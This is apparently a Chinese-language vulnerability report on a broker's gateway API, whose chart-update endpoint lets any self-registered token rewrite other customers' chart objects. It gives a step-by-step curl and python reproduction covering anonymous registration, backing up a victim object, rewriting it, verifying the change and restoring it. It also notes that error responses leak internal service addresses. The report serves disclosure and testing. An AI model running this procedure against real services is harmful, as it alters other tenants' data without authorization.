## 结论
`gateway-api.<broker>` 的 `PUT /Chart/{chart_id}?api-version=1` 只校验 Bearer 令牌存在/有效，
**不校验图表归属**。任意自注册（无需邮箱验证）令牌即可改写他人图表对象；PUT 返回 `200 "true"`，
`GET` 回读 `name` 已被改为攻击者标记，而 `client_id` 保持原主人不变 —— 说明是按路径 id 定位记录、
无归属校验的字段级改写。

对照：`POST /Chart` 创建时 body 里的 `client_id` 会被强制改成令牌 `sub`（owner 不可伪造），
说明缺归属校验的只有「按 id 的 PUT」。

## 前置
1. 一个自注册真令牌：`POST /business-account/register?api-version=1`，任意邮箱+口令，
   无邮箱验证/人机校验（`sub` 为新用户名下）。
2. 目标 `chart_id` 为小整数，先用 `GET /Chart/{id}` 确认其 `client_id` 与令牌 `sub` 不同
   （相同则只是改自己，不算越权）。
3. 直连目标；本机挂代理时 `curl --noproxy '*'`（python `trust_env=False`）。
   该 API 偶发慢（实测 ≥3.6s/请求），超时给足，别用 1–2s 超时判失败。

## 复现
```bash
B='https://gateway-api.<BROKER>'

# 0) 匿名注册取令牌（无需邮箱验证）
TOK=$(curl -sk --noproxy '*' -X POST "$B/business-account/register?api-version=1" \
  -H 'Content-Type: application/json' \
  -d '{"email":"qa-<ts>@example-openmail.cc","password":"<REDACTED>","origen":1,"version":1}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')

# 1) 本人基线必须为空，否则命中的对象归属不明
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" "$B/Chart?api-version=1"   # 期望 []

# 2) 备份受害者对象（client_id 应 ≠ 令牌 sub）
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" -o victim.json "$B/Chart/2?api-version=1"
# 期望 {"id":2,"client_id":423187,"name":"...","data":"..."}

# 3) 只改 name，其余字段原样回写
python3 - <<'PY'
import json
o=json.load(open('victim.json')); o['name']='qa-chart-w1-<ts>'
json.dump(o,open('put.json','w'))
PY
curl -sk --noproxy '*' -X PUT "$B/Chart/2?api-version=1" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  --data-binary @put.json          # 期望 200 / "true"

# 4) 回读验证（关键判据）
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" "$B/Chart/2?api-version=1"
# 期望 name=qa-chart-w1-<ts>，client_id 仍为原主人

# 5) 第二个/第三个 id 换唯一名复现（排除缓存/偶然，并证明跨客户）
#    对 id=3、id=10 重复步骤 2–4
# 6) 必须复原
curl -sk --noproxy '*' -X PUT "$B/Chart/2?api-version=1" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  --data-binary @victim.json
# 再 GET 与备份 JSON 逐字段比对，确认 identical
```

## 判据
- PUT 返回 `200` + body `true` 只是必要条件，**必须 GET 回读**看到新值才算成立；
- 回读中 `client_id` 仍为原主人 → 是「按路径 id 无归属校验」，不是「令牌万能」；
- 多个 chart_id 分属不同 client_id 均能改写 → 跨租户；
- 对照：无 Authorization → 401（`{"title":"Unauthorized","status":401}`）；
  不存在 id → 404（且 detail 泄露下游内部服务地址）。若这两条也 200/true，则结论要改写为「无鉴权」。

## 常见失败原因
- 令牌 `sub` 与目标对象 `client_id` 相同 → 不是越权，只是改自己。
- 目标 id 不存在 → 404（该 API 不会按 PUT 建新记录）。
- PUT body 缺 `data` 或字段名不一致 → 业务侧拒绝/空更新；务必用 GET 原对象改一个字段再回写。
- 该 API 慢（≥3.6s/请求），短超时会误判失败。
- 本机代理导致假 200/假 401。

## 边界
- `DELETE /Chart/{id}` 的归属校验未在他人对象上验证（仅在自建对象上得到 200 true + 删除后 404），
  **不要据此宣称可删除他人数据**。
- 只做可回滚字段（name）的改写，改完必须用原始备份复原并回读比对。